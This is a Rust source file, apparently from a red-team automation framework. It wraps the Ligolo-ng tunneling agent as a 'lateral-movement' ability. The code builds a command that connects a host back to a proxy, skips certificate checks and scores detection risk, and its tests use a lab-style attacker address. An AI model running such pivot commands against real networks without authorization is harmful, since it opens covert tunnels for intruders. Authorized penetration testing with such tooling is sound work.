use crate::backends::{Ability, AbilityParams, RiskScore};

pub struct LigoloAgent;

impl Ability for LigoloAgent {
    fn id(&self) -> &'static str { "ligolo_agent_connect" }
    fn name(&self) -> &'static str { "Ligolo-ng agent" }
    fn category(&self) -> &'static str { "lateral-movement" }

    fn build_command(&self, params: &AbilityParams) -> Result<String, String> {
        let proxy_host = params.get("proxy_host").ok_or("missing required param: proxy_host")?;
        let proxy_port = params.get("proxy_port").ok_or("missing required param: proxy_port")?;
        Ok(format!("agent -connect {proxy_host}:{proxy_port} -ignore-cert"))
    }

    fn editable_fields(&self) -> &'static [&'static str] {
        &["proxy_host", "proxy_port"]
    }

    fn risk(&self) -> RiskScore {
        RiskScore { detection_risk: 0.5, reversibility: 1.0, blast_radius: 0.5 }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builds_exact_command() {
        let p = AbilityParams::new().with("proxy_host", "10.10.14.5").with("proxy_port", "11601");
        assert_eq!(LigoloAgent.build_command(&p).unwrap(), "agent -connect 10.10.14.5:11601 -ignore-cert");
    }

    #[test]
    fn requires_proxy_port() {
        let p = AbilityParams::new().with("proxy_host", "10.10.14.5");
        assert_eq!(LigoloAgent.build_command(&p).unwrap_err(), "missing required param: proxy_port");
    }
}
